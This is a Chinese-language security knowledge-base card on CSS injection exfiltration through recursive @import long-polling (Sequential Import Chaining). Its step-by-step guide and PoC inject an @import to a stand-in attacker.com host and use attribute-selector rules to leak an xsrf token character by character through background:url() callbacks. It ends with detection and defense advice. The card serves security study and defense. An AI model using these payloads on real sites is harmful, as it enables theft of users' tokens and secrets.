---
id: web-generic-xs-leaks-css-import-recursion-sequential-exfil
title: CSS @import 递归长轮询链（SIC）：单次注入免刷新连续重新评估样式表，逐字符外带
type: scenario
domain: web
path: web/generic/xs-leaks
technique: css-import-recursion-sequential-exfil
tags:
- web
- css-injection
- xs-leaks
- exfiltration
- css-import
- long-polling
- no-reload
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-12'
updated: '2026-12-13'
verification:
  verified_by: V1099
  verified_at: '2026-12-13T01:06:16+08:00'
  notes: 已对照原文第7节与图04核对：@import 递归长轮询三段链、并发连接限制与 Firefox 多 style 标签处理、staging/lp/exfil PoC 均一致；未实测
url: /docs/web/generic/xs-leaks/web-generic-xs-leaks-css-import-recursion-sequential-exfil/
draft: false
kb_aliases:
- '@import 递归导入'
- Sequential Import Chaining
- SIC 外带
- '@import 长轮询'
- CSS 免刷新重新评估
---

## 一句话结论

当注入的 `<style>` 开头可控且 CSP 允许外部 `style-src` 时，可只注入一条 `@import url(//attacker/staging)`，让攻击者服务器以长轮询方式连续下发多段 CSS：每段命中候选字符触发一次 `background:url()` 回连，服务器收到回连后在同一批挂起的 `@import` 请求中返回“已知前缀+下一位候选”的下一段样式，从而在一次页面加载、无需 iframe/标签页重载的情况下完成多轮逐字符外带。

## 原理

- `@import` 规则让浏览器加载并解析外部样式表，且可以在样式表里继续 `@import`。攻击者把每个 `@import` 请求当作“可挂起的长轮询通道”：服务器先不响应，而是把连接留住。
- 三段式链：① 注入的 staging 载荷 `@import url(http://attacker/staging?len=N)` 触发服务器返回一批 `@import url(http://attacker/lp?len=0..N-1)`；② 这 N 个 `lp` 请求全部挂起；③ 当某个位置的回连到达（命中字符），服务器按新的已知前缀生成下一轮候选规则，并把它作为某个挂起 `lp` 请求的 200 响应返回；浏览器解析返回的新 CSS 后再次触发 `background:url()` 回连，循环推进直至全部字符泄露。
- 与“每轮重新加载页面/iframe”的传统 CSS 盲注相比，SIC 把重新评估次数从“页面加载次数”解耦为“长轮询响应次数”，因此适合注入 payload 长度受限、页面无法被反复框架化、或秘密在页面重新加载后就会重置的场景。
- 浏览器对同一域名有并发连接数限制（约 6 个），长轮询会占满这些连接；可把回连与 `lp` 分散到多个二级域名，或用多段 `<style>` 并行推进。
- Firefox 对 `@import` 的更新时机特殊：只有全部挂起请求返回后才会一起应用新样式；把载荷拆成多个独立的 `<style>@import url(...)</style>` 标签（如 len=1..8）可强制逐条响应时重新评估，Chrome 同样兼容这种写法。

## 触发条件

- 注入点位于样式上下文开头（能插入完整的 `@import`/`<style>`），HTML 注入通常满足。
- CSP 的 `style-src` 未禁止攻击者域名（允许外部样式表）。
- 秘密位于可被属性选择器匹配的属性（如 `input[value^=...]`）且页面不需要重载就能触发新的样式评估。
- 有可用的 CSS 命中后回连通道（`background:url()` 到攻击者域名，`img-src`/`default-src` 允许）。
- 可选：已知字符集以减少每轮规则数量。

## 利用步骤

1. 注入 `<style>@import url(http://attacker.com/staging?len=<秘密长度>);</style>`。
2. 服务器对 `staging` 返回一批挂起的 `lp` 导入，例如 `@import url(http://attacker.com/lp?len=0); ... len=N-1;`。
3. 对 `lp?len=0` 返回第 0 位的候选规则集（每个候选字符一条，命中即 `background:url(.../exfil?t=<候选>)`）。
4. 浏览器命中真实字符，发出 `exfil?t=<char>` 请求；服务器记录并把它拼进已知前缀。
5. 服务器生成“前缀+下一位候选”的规则，作为 `lp?len=1` 的响应返回；浏览器重新解析并触发下一次回连。
6. 重复步骤 4–5，直到拼出完整秘密；Firefox 环境改用多个 `<style>@import ...</style>` 标签承载各轮载荷。
7. 若长轮询连接被并发限制卡住，把 `lp`/`exfil` 分散到不同子域并适当增加挂起通道数。

## PoC

```html
<!-- 一次注入的 staging 载荷 -->
<style>@import url(http://attacker.com/staging?len=32);</style>
```

```text
# 服务器对 staging 的响应：一批挂起的长轮询导入
@import url(http://attacker.com/lp?len=0);
@import url(http://attacker.com/lp?len=1);
...
@import url(http://attacker.com/lp?len=31);
```

```css
/* 第 0 位长轮询（lp?len=0）返回的候选规则 */
input[name=xsrf][value^=a] { background: url(http://attacker.com/exfil?t=a); }
input[name=xsrf][value^=b] { background: url(http://attacker.com/exfil?t=b); }
/* ... 字符集全量 ... */

/* 收到首位 = s 后，lp?len=1 返回已知前缀规则 */
input[name=xsrf][value^=sa] { background: url(http://attacker.com/exfil?t=sa); }
input[name=xsrf][value^=sb] { background: url(http://attacker.com/exfil?t=sb); }
/* ... */
```

```html
<!-- Firefox 兼容：多个独立 style 标签逐条重新评估 -->
<style>@import url(https://attacker.com/payload?len=1)</style>
<style>@import url(https://attacker.com/payload?len=2)</style>
<style>@import url(https://attacker.com/payload?len=3)</style>
```

## 变体与关联

- 变体：把长轮询响应换成整段“按前缀生成的样式表”，可适配任意选择器（属性、:has、连字字体 URL 等），外带通道不必是 `background`。
- 变体：公开的 SIC（Sequential Import Chaining）自动化工具实现了 staging/lp 协议，可直接复用服务端骨架。
- 关联：`[[web-generic-xs-leaks-css-custom-property-var-fallback-exfil]]` 使用单轮 `@import` + var() 回退；本卡解决的是“多轮重新评估不重载页面”的问题，两者可组合（每轮响应内用 var() 汇聚多条候选）。
- 关联：`[[web-generic-xs-leaks-css-attribute-selector-exfil]]`（基础属性选择器外带原语）、`[[web-generic-xs-leaks-css-ligature-font-scrollbar-exfil]]`（无属性可匹配时的文本外带，同样可套进递归链）。
- 边界：CSP `style-src` 禁外部样式时整条链不可用；浏览器禁用 `@import` 外部域、或注入点不在样式开头时不可用；长轮询连接数与存活时间受浏览器/代理限制。

## 检测与防御

- 检测：CSS 中出现指向陌生域名的 `@import`；同一受害者对某域名的多个挂起长连接与随后的图片回连；短时间大量 `<style>@import` 注入。
- 防御：`style-src` 严格白名单（不允许任意 CDN）；禁止不可信输入进入 CSS 上下文；`img-src`/`connect-src` 限制外域；敏感属性值不放入可被选择器匹配的 DOM。
